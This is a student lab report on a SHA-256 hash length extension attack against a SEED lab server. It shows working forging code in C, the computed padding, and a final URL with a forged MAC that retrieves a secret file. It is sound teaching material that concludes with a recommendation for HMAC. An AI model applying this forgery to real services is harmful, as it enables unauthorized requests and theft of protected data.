# LOGBOOK 10 - FSI - Grupo 4 - Turno 13
## Hash Length Extension Attack — SEED Lab Report  
#### Team :

- Guilherme Sá, up202409670  
- Henrique Vilarinho, up202307037    
- Iara Brás, up202208825


---

# 1. Introduction

The purpose of this SEED laboratory exercise is to demonstrate a critical vulnerability in naïve MAC (Message Authentication Code) constructions that use:

```
MAC = SHA256(key || message)
```

This approach is insecure because SHA-256 is a Merkle–Damgård hash function, meaning that an attacker who knows:

- the **MAC of a legitimate message**, and  
- the **length of the secret key**,  

can compute a valid MAC for an *extended* message **without knowing the key**.

This is accomplished using a **length extension attack**, which exploits the predictable padding and chaining structure of SHA-256.

The lab tasks follow the three main steps required to perform the attack:

1. Compute and submit a **valid authenticated request** using the real key.  
2. Find the **exact SHA-256 padding** that the algorithm applies internally.  
3. Perform a final **compression function step** to extend the message and forge a new MAC.

---

# 2. Task 1 — Sending a Valid Request

## 2.1 Objective  
Construct and send a legitimate, authenticated request using the shared key from `key.txt`, to verify that the MAC mechanism works as expected.

---

## 2.2 Message Construction

We selected the group member name:

```
myname=GuilhermeSa
```

We used the UID/key pair from `key.txt`:

```
uid = 1001
key = 123456
```

The authenticated string used to compute the MAC is:

```
123456:myname=GuilhermeSa&uid=1001&lstcmd=1
```

---

## 2.3 Computing the MAC

Using SHA-256:

```bash
echo -n "123456:myname=GuilhermeSa&uid=1001&lstcmd=1" | sha256sum
```

Result:

```
d27a4e6f30090ed1f5140b72eb082e702044be28d08fcc5accf8b8c5d11fa896
```

![Computing MAC](Pictures/Logbook10_ListDirectory_Result.png)

---

## 2.4 Valid Request Sent to Server

```text
http://www.seedlab-hashlen.com/?myname=GuilhermeSa&uid=1001&lstcmd=1&mac=d27a4e6f30090ed1f5140b72eb082e702044be28d08fcc5accf8b8c5d11fa896
```

This request was accepted by the server, which returned the expected file listing.

---

![Result of ListDirectory Request](Pictures/Logbook10__ListDirectory.png)

---

## 2.5 Valid Download Request (still using real key)

Authenticated string:

```
123456:myname=GuilhermeSa&uid=1001&lstcmd=1&download=secret.txt

```

SHA-256:

```
ad5abe1fc3a3c7c47887274ca3db43f45b874345325bafb1e0a0a9aebdb312bd
```

![Download Request MAC](Pictures/Logbook10_Download_URL.png)

URL:

```text
http://www.seedlab-hashlen.com/?myname=GuilhermeSa&uid=1001&lstcmd=1&download=secret.txt&mac=ad5abe1fc3a3c7c47887274ca3db43f45b874345325bafb1e0a0a9aebdb312bd
```

This request succeeded and returned `secret.txt`.

---

![Result of Download Request](Pictures/Logbook10_Download_Result.png)

---

# 3. Task 2 — Computing SHA-256 Padding

## 3.1 Objective  
Determine the exact padding that SHA-256 would add to the message:

```
123456:myname=GuilhermeSa&uid=1001&lstcmd=1
```

This is necessary so we can append new data (a malicious extension) while maintaining SHA-256 internal consistency.

---

## 3.2 Message Length

We counted the bytes:

```
Total length = 43 bytes
```

Length in bits:

```
43 × 8 = 344 = 0x158
```

---

## 3.3 SHA-256 Padding Structure

SHA-256 padding structure:

1. `0x80`
2. Enough `0x00` bytes to reach length ≡ 56 mod 64  
3. 8-byte big-endian length field

Computation:

- Message length: 43  
- After adding `0x80`: 44  
- Need to reach 56 → **12 zero bytes**  
- Add 8-byte length field: `00 00 00 00 00 00 01 58`

---

## 3.4 Final Padding (raw bytes)

Based on the message length (43 bytes), the SHA-256 padding generated is:

```
\x80
\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00
\x00\x00\x00\x00\x00\x00\x01\x58
```

---

## 3.5 Padding for URL (%-encoding)

To embed the padding inside the URL, every byte must be percent-encoded:

```
%80%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%01%58
```

---

# 4. Task 3 — Length Extension Attack

## 4.1 Objective

This task aims to exploit the SHA-256 length extension vulnerability to generate a valid MAC **without using the secret key**.

---

## 4.2 Breaking the Original MAC into SHA-256 Words

Original MAC:

```
d27a4e6f30090ed1f5140b72eb082e702044be28d08fcc5accf8b8c5d11fa896
```

Split into 8 words:

```
d27a4e6f
30090ed1
f5140b72
eb082e70
2044be28
d08fcc5a
ccf8b8c5
d11fa896
```

---

## 4.3 length_ext.c Code

```c
#include <stdio.h>
#include <arpa/inet.h>
#include <openssl/sha.h>

int main() {
    int i;
    unsigned char buffer[SHA256_DIGEST_LENGTH];
    SHA256_CTX c;

    SHA256_Init(&c);

    for (i = 0; i < 64; i++)
        SHA256_Update(&c, "*", 1);

    c.h[0] = htole32(0xd27a4e6f);
    c.h[1] = htole32(0x30090ed1);
    c.h[2] = htole32(0xf5140b72);
    c.h[3] = htole32(0xeb082e70);
    c.h[4] = htole32(0x2044be28);
    c.h[5] = htole32(0xd08fcc5a);
    c.h[6] = htole32(0xccf8b8c5);
    c.h[7] = htole32(0xd11fa896);

    SHA256_Update(&c, "&download=secret.txt", 20);

    SHA256_Final(buffer, &c);

    for (i = 0; i < 32; i++)
        printf("%02x", buffer[i]);
    printf("\n");
}
```

![length_ext.c](Pictures/Logbook10_length_ext.png)

---

## 4.4 Forged MAC Output

```
b73e82e9880e1be31af7ff649cc2695576bf6fc769753d99050020d49eac4c49
```

---

## 4.5 Final Attack URL

```
http://www.seedlab-hashlen.com/?myname=GuilhermeSa&uid=1001&lstcmd=1%80%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%01%58&download=secret.txt&mac=b73e82e9880e1be31af7ff649cc2695576bf6fc769753d99050020d49eac4c49
```

![Result of Attack](Pictures/Logbook10_Task3_Result.png)

---

## 5. Conclusion

We successfully demonstrated a SHA-256 length extension attack, forging a valid MAC without the secret key.  
This proves that **MAC = SHA256(key || message)** is insecure and should be replaced with **HMAC**.

